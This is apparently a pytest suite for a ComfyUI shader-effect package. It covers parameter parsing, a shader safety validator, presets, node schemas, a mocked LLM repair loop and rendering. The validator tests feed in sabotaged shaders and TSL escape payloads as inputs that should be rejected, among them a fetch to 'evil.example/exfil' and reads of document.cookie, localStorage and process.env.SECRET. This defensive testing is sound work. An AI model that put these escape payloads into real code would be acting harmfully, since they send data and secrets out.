"""Comprehensive pytest suite for ComfyUI-WeaveGenEffect."""

from __future__ import annotations

import asyncio
import json
import math
from pathlib import Path

import numpy as np
import pytest
from PIL import Image

import comfyui_weave_gen_effect as pkg
from comfyui_weave_gen_effect import (
    NODE_CLASS_MAPPINGS,
    NODE_DISPLAY_NAME_MAPPINGS,
    PRESET_ORDER,
    SHADER_LIBRARY,
    ShaderValidationError,
    WeaveGenEffectCompile,
    WeaveGenEffectExtension,
    WeaveGenEffectRender,
    comfy_entrypoint,
    compile_shader,
    get_preset,
    get_preset_source,
    moderngl_available,
    parse_param_annotations,
    render_shader,
    resolve_param_values,
    select_offline_preset,
    unwrap_node_output,
    validate_shader,
)

REPO_ROOT = Path(__file__).resolve().parent.parent


def _make_test_card(height: int = 128, width: int = 160) -> np.ndarray:
    """Create a rich, asymmetric synthetic RGB test card `[1, H, W, 3]` float32."""
    yy, xx = np.mgrid[0:height, 0:width].astype(np.float32)
    u = xx / float(width)
    v = yy / float(height)  # 0 at top, 1 at bottom

    img = np.zeros((height, width, 3), dtype=np.float32)
    # Distinct top vs bottom color ramp (catches Y-flip bugs immediately!)
    img[..., 0] = np.clip(0.15 + 0.75 * u * (1.0 - 0.5 * v), 0.0, 1.0)
    img[..., 1] = np.clip(0.10 + 0.70 * (1.0 - v), 0.0, 1.0)
    img[..., 2] = np.clip(0.20 + 0.75 * v, 0.0, 1.0)

    # High-contrast luminous sun disc in upper-right quadrant
    dist_sun = np.sqrt((u - 0.75) ** 2 + (v - 0.25) ** 2)
    sun = np.clip(1.0 - dist_sun / 0.16, 0.0, 1.0) ** 1.5
    img[..., 0] = np.clip(img[..., 0] + sun * 0.95, 0.0, 1.0)
    img[..., 1] = np.clip(img[..., 1] + sun * 0.85, 0.0, 1.0)
    img[..., 2] = np.clip(img[..., 2] + sun * 0.55, 0.0, 1.0)

    # Sharp vertical checker bars in lower-left for frequency/refraction response
    mask = (u > 0.10) & (u < 0.45) & (v > 0.55) & (v < 0.88)
    stripes = ((xx.astype(np.int32) // 6) % 2 == 0) & mask
    img[stripes] = np.array([0.98, 0.18, 0.36], dtype=np.float32)
    return img[None, ...]


def _psnr_db(a: np.ndarray, b: np.ndarray) -> float:
    mse = float(np.mean((a.astype(np.float64) - b.astype(np.float64)) ** 2))
    if mse <= 1e-12:
        return float("inf")
    return 10.0 * math.log10(1.0 / mse)


# ---------------------------------------------------------------------------
# 1. @param Parsing Tests
# ---------------------------------------------------------------------------

def test_parse_all_six_param_types_and_options():
    src = """\
// @param u_gain float default=0.75 min=0.0 max=2.0 step=0.05 label="Master Gain" group="Tone"
// @param u_steps int default=8 min=1 max=32 step=1 label="Sample Steps"
// @param u_center vec2 default=0.5,0.25 min=0.0 max=1.0 step=0.01 label="Focus Center"
// @param u_weights vec3 default=(1.0,0.8,0.6) min=0.0 max=2.0 step=0.05 label="Channel Weights"
// @param u_tint color default=#ff7a45 label="Warm Tint"
// @param u_rgb_tint color default=0.2,0.4,0.8
// @param u_enabled bool default=true label="Enable FX"
"""
    params, errors, warnings = parse_param_annotations(src)
    assert errors == []
    assert warnings == []
    assert len(params) == 7

    by_name = {p["name"]: p for p in params}
    assert by_name["u_gain"] == {
        "name": "u_gain",
        "type": "float",
        "label": "Master Gain",
        "group": "Tone",
        "default": 0.75,
        "min": 0.0,
        "max": 2.0,
        "step": 0.05,
    }
    assert by_name["u_steps"]["default"] == 8 and isinstance(by_name["u_steps"]["default"], int)
    assert by_name["u_center"]["default"] == [0.5, 0.25]
    assert by_name["u_weights"]["default"] == [1.0, 0.8, 0.6]
    assert by_name["u_tint"]["default"] == "#ff7a45"
    assert by_name["u_tint"]["rgb"] == [1.0, 0.4784, 0.2706]
    assert by_name["u_rgb_tint"]["label"] == "Rgb Tint"
    assert by_name["u_rgb_tint"]["default"] == "#3366cc"
    assert by_name["u_enabled"]["default"] is True


@pytest.mark.parametrize(
    "line,expected_code",
    [
        ('// @param u_bad float default=0.5 min=2.0 max=1.0 label="Bad Range"', "INVALID_PARAM_RANGE"),
        ('// @param u_bad float default=5.0 min=0.0 max=1.0 label="Out Of Bounds"', "PARAM_DEFAULT_OUT_OF_RANGE"),
        ('// @param u_bad float default=0.5 min=0.0 max=1.0 step=0.0', "INVALID_PARAM_STEP"),
        ('// @param u_bad int default=1.5 min=0 max=10', "INVALID_PARAM_VALUE"),
        ('// @param u_bad matrix default=1.0', "INVALID_PARAM_TYPE"),
        ('// @param u_time float default=0.5 min=0.0 max=1.0', "RESERVED_PARAM_NAME"),
        ('// @param 123bad float default=0.5', "INVALID_PARAM_NAME"),
        ('// @param u_bad float default=0.5 label="unclosed', "INVALID_PARAM_SYNTAX"),
        ('// @param u_bad color default=1.5,0.0,0.0', "INVALID_PARAM_VALUE"),
    ],
)
def test_parse_param_malformed_cases(line: str, expected_code: str):
    params, errors, _ = parse_param_annotations(line)
    assert params == []
    assert any(e["code"] == expected_code for e in errors), errors


def test_parse_duplicate_param_rejected():
    src = """\
// @param u_amt float default=0.5 min=0.0 max=1.0
// @param u_amt float default=0.8 min=0.0 max=1.0
"""
    params, errors, _ = parse_param_annotations(src)
    assert len(params) == 1
    assert any(e["code"] == "DUPLICATE_PARAM" for e in errors)


# ---------------------------------------------------------------------------
# 2. Safety Validator Sabotage Tests (GLSL & TSL)
# ---------------------------------------------------------------------------

_BASE_SAFE_GLSL = """\
// @param u_gain float default=1.0 min=0.0 max=2.0 step=0.01 label="Gain"
uniform sampler2D u_tex;
uniform vec2 u_resolution;
uniform float u_time;
uniform float u_gain;
void mainImage(out vec4 fragColor, in vec2 fragCoord) {
    vec2 uv = fragCoord / max(u_resolution, vec2(1.0));
    vec3 col = texture(u_tex, uv).rgb * u_gain;
    fragColor = vec4(clamp(col, 0.0, 1.0), 1.0);
}
"""


def test_validator_accepts_clean_glsl_with_structured_report():
    rep = validate_shader(_BASE_SAFE_GLSL, target_lang="glsl_webgl2")
    assert rep["valid"] is True
    assert rep["errors"] == []
    assert rep["warnings"] == []
    assert len(rep["params"]) == 1
    assert rep["uniforms"]["u_tex"] == "sampler2D"
    assert rep["uniforms"]["u_gain"] == "float"
    assert len(rep["hash"]) == 64


@pytest.mark.parametrize(
    "sabotaged_glsl,expected_code",
    [
        # Unbounded while(true)
        (
            _BASE_SAFE_GLSL.replace("vec3 col =", "while(true) {} vec3 col ="),
            "UNBOUNDED_LOOP",
        ),
        # Infinite for(;;)
        (
            _BASE_SAFE_GLSL.replace("vec3 col =", "for (;;) { break; } vec3 col ="),
            "UNBOUNDED_LOOP",
        ),
        # Non-converging loop
        (
            _BASE_SAFE_GLSL.replace("vec3 col =", "for (int i = 0; i < 10; i--) {} vec3 col ="),
            "UNBOUNDED_LOOP",
        ),
        # Dynamic uniform loop bound
        (
            _BASE_SAFE_GLSL.replace("vec3 col =", "for (float i = 0.0; i < u_gain; i += 1.0) {} vec3 col ="),
            "UNBOUNDED_LOOP",
        ),
        # Excessive iteration count (> 256)
        (
            _BASE_SAFE_GLSL.replace("vec3 col =", "for (int i = 0; i < 300; i++) {} vec3 col ="),
            "EXCESSIVE_LOOP_ITERATIONS",
        ),
        # Excessive nested loops (100 * 100 = 10000 > 4096)
        (
            _BASE_SAFE_GLSL.replace(
                "vec3 col =",
                "for (int i = 0; i < 100; i++) { for (int j = 0; j < 100; j++) {} } vec3 col =",
            ),
            "EXCESSIVE_NESTED_LOOP_ITERATIONS",
        ),
        # Missing mainImage entrypoint
        (
            _BASE_SAFE_GLSL.replace("mainImage", "badEntry"),
            "MISSING_ENTRYPOINT",
        ),
        # Missing u_tex input texture
        (
            _BASE_SAFE_GLSL.replace("uniform sampler2D u_tex;", ""),
            "MISSING_INPUT_TEXTURE",
        ),
        # Missing uniform declaration for @param
        (
            _BASE_SAFE_GLSL.replace("uniform float u_gain;", ""),
            "MISSING_UNIFORM_DECLARATION",
        ),
        # Type mismatch between @param and uniform
        (
            _BASE_SAFE_GLSL.replace("uniform float u_gain;", "uniform vec3 u_gain;"),
            "UNIFORM_TYPE_MISMATCH",
        ),
        # Unannotated custom uniform
        (
            _BASE_SAFE_GLSL.replace("uniform float u_gain;", "uniform float u_gain;\nuniform float u_secret;"),
            "UNANNOTATED_UNIFORM",
        ),
        # Forbidden #include directive
        (
            '#include "evil.glsl"\n' + _BASE_SAFE_GLSL,
            "FORBIDDEN_GLSL_CONSTRUCT",
        ),
        # Direct recursion
        (
            _BASE_SAFE_GLSL.replace(
                "void mainImage",
                "float boom(float x) { return boom(x - 1.0); }\nvoid mainImage",
            ),
            "RECURSION_FORBIDDEN",
        ),
    ],
)
def test_validator_rejects_glsl_sabotage(sabotaged_glsl: str, expected_code: str):
    rep = validate_shader(sabotaged_glsl, target_lang="glsl_webgl2")
    assert rep["valid"] is False
    codes = {e["code"] for e in rep["errors"]}
    assert expected_code in codes, f"Expected {expected_code}, got {rep['errors']}"


def test_validator_discard_warning_flag_and_abuse():
    one_discard = _BASE_SAFE_GLSL.replace("vec3 col =", "if (uv.x < 0.0) discard; vec3 col =")
    rep_warn = validate_shader(one_discard, target_lang="glsl_webgl2", forbid_discard=False)
    assert rep_warn["valid"] is True
    assert any(w["code"] == "DISCARD_USAGE" for w in rep_warn["warnings"])

    rep_forbid = validate_shader(one_discard, target_lang="glsl_webgl2", forbid_discard=True)
    assert rep_forbid["valid"] is False
    assert any(e["code"] == "FORBIDDEN_DISCARD" for e in rep_forbid["errors"])

    abuse = _BASE_SAFE_GLSL.replace(
        "vec3 col =",
        "if (uv.x < 0.0) discard; if (uv.y < 0.0) discard; if (uv.x > 2.0) discard; if (uv.y > 2.0) discard; vec3 col =",
    )
    rep_abuse = validate_shader(abuse, target_lang="glsl_webgl2", forbid_discard=False)
    assert rep_abuse["valid"] is False
    assert any(e["code"] == "DISCARD_ABUSE" for e in rep_abuse["errors"])


@pytest.mark.parametrize(
    "payload,expected_code",
    [
        ("eval('alert(1)')", "FORBIDDEN_TSL_ESCAPE"),
        ("const f = new Function('return 1')", "FORBIDDEN_TSL_ESCAPE"),
        ("fetch('https://evil.example/exfil')", "FORBIDDEN_TSL_ESCAPE"),
        ("const x = window.localStorage.getItem('k')", "FORBIDDEN_TSL_ESCAPE"),
        ("const c = document.cookie", "FORBIDDEN_TSL_ESCAPE"),
        ("const p = process.env.SECRET", "FORBIDDEN_TSL_ESCAPE"),
        ("import('fs')", "FORBIDDEN_TSL_ESCAPE"),
        ("Loop(400, ({ i }) => {})", "EXCESSIVE_LOOP_ITERATIONS"),
    ],
)
def test_validator_rejects_tsl_escapes(payload: str, expected_code: str):
    tsl = f"""\
// @param u_gain float default=1.0 min=0.0 max=2.0 label="Gain"
import {{ Fn, uv, texture, uniform }} from "three/tsl";
export function buildEffect(u_tex, overrides = {{}}) {{
    const u_gain = uniform(overrides.u_gain ?? 1.0);
    {payload};
    return Fn(() => texture(u_tex, uv()).mul(u_gain));
}}
"""
    rep = validate_shader(tsl, target_lang="three_tsl")
    assert rep["valid"] is False
    assert any(e["code"] == expected_code for e in rep["errors"]), rep["errors"]


# ---------------------------------------------------------------------------
# 3. Curated Library & Preset Parity
# ---------------------------------------------------------------------------

def test_all_six_presets_valid_in_glsl_and_tsl():
    assert len(PRESET_ORDER) == 6
    for pid in PRESET_ORDER:
        for lang in ("glsl_webgl2", "three_tsl"):
            src = get_preset_source(pid, target_lang=lang)
            rep = validate_shader(src, target_lang=lang)
            assert rep["valid"] is True, f"{pid} ({lang}) failed: {rep['errors']}"
            assert rep["warnings"] == []
            assert len(rep["params"]) >= 5


def test_offline_prompt_matching_and_aliases():
    assert select_offline_preset("fluted prism glass refraction").id == "chromatic_glass_refract"
    assert select_offline_preset("anamorphic sci-fi lens streak bloom").id == "anomorphic_bloom_grade"
    assert get_preset("anamorphic_bloom_grade").id == "anomorphic_bloom_grade"
    assert select_offline_preset("retro Sony Trinitron CRT scanlines").id == "crt_phosphor_scanline"
    assert select_offline_preset("risograph halftone zine print").id == "halftone_risograph_print"
    assert select_offline_preset("iridescent liquid mercury chrome").id == "liquid_metal_iridescence"
    assert select_offline_preset("35mm Kodak CineStill red halation").id == "cinematic_film_halation"


# ---------------------------------------------------------------------------
# 4. ComfyUI V3 Schema + V1 Compatibility
# ---------------------------------------------------------------------------

def test_v3_entrypoint_and_schemas():
    ext = asyncio.run(comfy_entrypoint())
    assert isinstance(ext, WeaveGenEffectExtension)
    nodes = asyncio.run(ext.get_node_list())
    assert nodes == [WeaveGenEffectCompile, WeaveGenEffectRender]

    c_schema = WeaveGenEffectCompile.define_schema()
    assert c_schema.node_id == "WeaveGenEffectCompile"
    assert [inp.id for inp in c_schema.inputs] == [
        "prompt",
        "target_lang",
        "provider",
        "seed",
        "existing_shader_code",
    ]
    assert [out.display_name for out in c_schema.outputs] == [
        "shader_code",
        "params_json",
        "validation_json",
    ]

    r_schema = WeaveGenEffectRender.define_schema()
    assert r_schema.node_id == "WeaveGenEffectRender"
    assert [inp.id for inp in r_schema.inputs] == [
        "image",
        "shader_code",
        "params_json",
        "overrides_json",
        "time_sec",
        "output_width",
        "output_height",
    ]
    assert pkg.WEB_DIRECTORY == "./web/js"


def test_v1_compat_mappings_and_execution():
    assert set(NODE_CLASS_MAPPINGS.keys()) == {"WeaveGenEffectCompile", "WeaveGenEffectRender"}
    assert set(NODE_DISPLAY_NAME_MAPPINGS.keys()) == {"WeaveGenEffectCompile", "WeaveGenEffectRender"}

    compile_v1 = NODE_CLASS_MAPPINGS["WeaveGenEffectCompile"]()
    input_types = compile_v1.INPUT_TYPES()
    assert "prompt" in input_types["required"]
    assert "existing_shader_code" in input_types["optional"]

    out = compile_v1.run(
        prompt="halftone risograph print",
        target_lang="glsl_webgl2",
        provider="offline_library",
        seed=42,
    )
    shader_code, params_json, validation_json = out["result"]
    assert json.loads(validation_json)["valid"] is True
    assert len(json.loads(params_json)) == 7

    render_v1 = NODE_CLASS_MAPPINGS["WeaveGenEffectRender"]()
    img = _make_test_card(96, 128)
    rendered = render_v1.run(
        image=img,
        shader_code=shader_code,
        params_json=params_json,
        overrides_json="{}",
        time_sec=0.25,
        output_width=0,
        output_height=0,
    )
    out_img = rendered["result"][0]
    assert out_img.shape == img.shape
    assert float(out_img.std()) > 0.05


# ---------------------------------------------------------------------------
# 5. Mocked LLM Compile-and-Repair Loop
# ---------------------------------------------------------------------------

def test_llm_compile_and_repair_loop_recovers_from_sabotage():
    prompts_seen: list[list[dict[str, str]]] = []
    responses = [
        # Attempt 1: unsafe infinite loop + missing u_tex
        """```glsl
// @param u_power float default=1.2 min=0.1 max=3.0 label="Power"
uniform vec2 u_resolution;
uniform float u_time;
uniform float u_power;
void mainImage(out vec4 fragColor, in vec2 fragCoord) {
    while (true) {}
    fragColor = vec4(1.0);
}
```""",
        # Attempt 2: clean repaired shader!
        """Here is the fixed shader:
```glsl
// @param u_power float default=1.2 min=0.1 max=3.0 step=0.05 label="Gamma Power"
uniform sampler2D u_tex;
uniform vec2 u_resolution;
uniform float u_time;
uniform float u_power;
void mainImage(out vec4 fragColor, in vec2 fragCoord) {
    vec2 uv = fragCoord / max(u_resolution, vec2(1.0));
    vec3 src = texture(u_tex, clamp(uv, 0.001, 0.999)).rgb;
    fragColor = vec4(pow(clamp(src, 0.0, 1.0), vec3(u_power)), 1.0);
}
```""",
    ]

    def fake_llm(messages: list[dict[str, str]], _seed: int) -> str:
        prompts_seen.append(messages)
        return responses[len(prompts_seen) - 1]

    res = compile_shader(
        prompt="custom gamma power curve",
        target_lang="glsl_webgl2",
        provider="openai_compat",
        seed=7,
        max_retries=3,
        provider_fn=fake_llm,
    )
    assert res.valid is True
    assert res.attempts == 2
    assert res.repaired is True
    # Confirm repair turn fed exact validator error codes back to the model
    repair_msg = prompts_seen[1][-1]["content"]
    assert "UNBOUNDED_LOOP" in repair_msg
    assert "MISSING_INPUT_TEXTURE" in repair_msg

    report = json.loads(res.validation_json)
    assert report["compiler"]["repaired"] is True
    assert len(report["compiler"]["repair_history"]) == 2
    assert report["compiler"]["repair_history"][0]["valid"] is False
    assert report["compiler"]["repair_history"][1]["valid"] is True


def test_llm_exhausted_retries_and_render_refuses_unsafe_shader():
    def always_bad(_messages: list[dict[str, str]], _seed: int) -> str:
        return "```glsl\nvoid mainImage(out vec4 c, in vec2 p) { while(true){} }\n```"

    res = compile_shader(
        prompt="bad shader",
        target_lang="glsl_webgl2",
        provider="anthropic_compat",
        max_retries=2,
        provider_fn=always_bad,
    )
    assert res.valid is False
    assert res.attempts == 2
    report = json.loads(res.validation_json)
    assert report["compiler"]["exhausted_retries"] is True

    with pytest.raises(ShaderValidationError):
        render_shader(_make_test_card(64, 64), res.shader_code)


# ---------------------------------------------------------------------------
# 6. Deterministic GPU + CPU Render & Parameter Responsiveness Tests
# ---------------------------------------------------------------------------

def _available_backends() -> list[str]:
    backends = ["numpy"]
    if moderngl_available():
        backends.insert(0, "moderngl")
    return backends


@pytest.mark.parametrize("backend", _available_backends())
@pytest.mark.parametrize("preset_id", PRESET_ORDER)
def test_all_presets_render_deterministically_with_non_trivial_variance(backend: str, preset_id: str):
    img = _make_test_card(96, 128)
    glsl = get_preset_source(preset_id, "glsl_webgl2")

    r1 = render_shader(img, glsl, time_sec=0.4, backend=backend)
    r2 = render_shader(img, glsl, time_sec=0.4, backend=backend)

    assert r1.backend == backend
    assert r1.image.shape == (1, 96, 128, 3)
    assert r1.image.dtype == np.float32
    assert np.all(np.isfinite(r1.image))
    assert float(r1.image.min()) >= 0.0 and float(r1.image.max()) <= 1.0
    assert float(r1.image.std()) > 0.05, f"{preset_id} on {backend} looks flat/blank!"
    # Strictly deterministic
    np.testing.assert_allclose(r1.image, r2.image, atol=1e-6)
    # Effect visibly transforms the input image
    mae_vs_input = float(np.mean(np.abs(r1.image - img)))
    assert mae_vs_input > 0.01, f"{preset_id} on {backend} had negligible effect ({mae_vs_input})"


@pytest.mark.parametrize("backend", _available_backends())
@pytest.mark.parametrize(
    "preset_id,param_name,low_val,high_val",
    [
        ("chromatic_glass_refract", "u_refraction", 0.0, 1.4),
        ("anomorphic_bloom_grade", "u_intensity", 0.0, 2.2),
        ("crt_phosphor_scanline", "u_scanlines", 0.0, 0.95),
        ("halftone_risograph_print", "u_dot_scale", 30.0, 150.0),
        ("liquid_metal_iridescence", "u_metallic", 0.05, 0.98),
        ("cinematic_film_halation", "u_halation", 0.0, 1.9),
    ],
)
def test_parameter_slider_responsiveness_changes_psnr_and_mae(
    backend: str,
    preset_id: str,
    param_name: str,
    low_val: float,
    high_val: float,
):
    img = _make_test_card(96, 128)
    glsl = get_preset_source(preset_id, "glsl_webgl2")

    out_low = render_shader(
        img,
        glsl,
        overrides_json=json.dumps({param_name: low_val}),
        time_sec=0.5,
        backend=backend,
    ).image
    out_high = render_shader(
        img,
        glsl,
        overrides_json=json.dumps({param_name: high_val}),
        time_sec=0.5,
        backend=backend,
    ).image

    mae = float(np.mean(np.abs(out_high - out_low)))
    psnr = _psnr_db(out_low, out_high)
    assert mae > 0.015, f"{preset_id}.{param_name} ({backend}) barely changed output (MAE={mae:.5f})"
    assert psnr < 36.0, f"{preset_id}.{param_name} ({backend}) PSNR too high ({psnr:.2f} dB)"


def test_v3_compile_to_render_pipeline_batch_and_resize():
    compile_out = WeaveGenEffectCompile.execute(
        prompt="crt phosphor scanline",
        target_lang="glsl_webgl2",
        provider="offline_library",
        seed=1,
    )
    (shader_code, params_json, validation_json), ui = unwrap_node_output(compile_out)
    assert json.loads(validation_json)["valid"] is True
    assert ui is not None and ui["preset_id"] == ["crt_phosphor_scanline"]

    # Batch of 2 frames resized to 192x144
    frame = _make_test_card(96, 128)[0]
    batch = np.stack([frame, frame], axis=0)
    render_out = WeaveGenEffectRender.execute(
        image=batch,
        shader_code=shader_code,
        params_json=params_json,
        overrides_json=json.dumps({"u_curvature": 0.35, "u_scanlines": 0.7}),
        time_sec=1.0,
        output_width=192,
        output_height=144,
    )
    (out_batch,), render_ui = unwrap_node_output(render_out)
    assert out_batch.shape == (2, 144, 192, 3)
    assert render_ui is not None and render_ui["dimensions"] == [{"width": 192, "height": 144}]


@pytest.mark.skipif(not moderngl_available(), reason="ModernGL GPU context not available")
def test_moderngl_upright_orientation_and_exact_custom_shader_math():
    """Verify ModernGL does NOT flip Y upside-down and binds arbitrary custom GLSL math accurately."""
    # Top half bright red, bottom half bright blue
    img = np.zeros((1, 64, 64, 3), dtype=np.float32)
    img[0, :32, :, :] = [0.9, 0.1, 0.1]
    img[0, 32:, :, :] = [0.1, 0.1, 0.9]

    passthrough_tint = """\
// @param u_scale float default=0.5 min=0.0 max=1.0 step=0.01 label="Scale"
uniform sampler2D u_tex;
uniform vec2 u_resolution;
uniform float u_time;
uniform float u_scale;
void mainImage(out vec4 fragColor, in vec2 fragCoord) {
    vec2 uv = fragCoord / max(u_resolution, vec2(1.0));
    vec3 c = texture(u_tex, uv).rgb * u_scale;
    fragColor = vec4(c, 1.0);
}
"""
    res = render_shader(
        img,
        passthrough_tint,
        overrides_json=json.dumps({"u_scale": 0.8}),
        backend="moderngl",
    )
    top_pixel = res.image[0, 8, 32]
    bot_pixel = res.image[0, 56, 32]
    np.testing.assert_allclose(top_pixel, [0.72, 0.08, 0.08], atol=0.02)
    np.testing.assert_allclose(bot_pixel, [0.08, 0.08, 0.72], atol=0.02)


def test_pil_image_interop_and_param_clamping():
    pil_in = Image.fromarray(np.full((64, 64, 3), 180, dtype=np.uint8), mode="RGB")
    glsl = get_preset_source("cinematic_film_halation", "glsl_webgl2")
    res = render_shader(
        pil_in,
        glsl,
        overrides_json=json.dumps({"u_halation": 99.0, "u_rings": 99}),
        backend="auto",
    )
    assert isinstance(res.image, Image.Image)
    assert res.image.size == (64, 64)
    # Out-of-range overrides are safely clamped to declared @param max bounds
    assert res.resolved_params["u_halation"] == 2.0
    assert res.resolved_params["u_rings"] == 4


def test_resolve_param_values_coercion_and_defaults():
    params, _, _ = parse_param_annotations(
        '// @param u_col color default=#112233\n// @param u_flag bool default=false\n// @param u_pos vec2 default=0.2,0.8 min=0.0 max=1.0\n'
    )
    resolved = resolve_param_values(
        params,
        {"u_col": "#ff0000", "u_flag": "true", "u_pos": "1.5,-0.5"},
    )
    assert resolved["u_col"] == [1.0, 0.0, 0.0]
    assert resolved["u_flag"] is True
    assert resolved["u_pos"] == [1.0, 0.0]


def test_root_entrypoint_and_js_preset_bundle_sync():
    root_init = REPO_ROOT / "__init__.py"
    assert root_init.exists()
    content = (REPO_ROOT / "web" / "js" / "presets.js").read_text(encoding="utf-8")
    for pid in PRESET_ORDER:
        assert f'"id": "{pid}"' in content
        assert SHADER_LIBRARY[pid].title in content
    assert (REPO_ROOT / "artifacts" / "weave_effects_proof.png").exists()

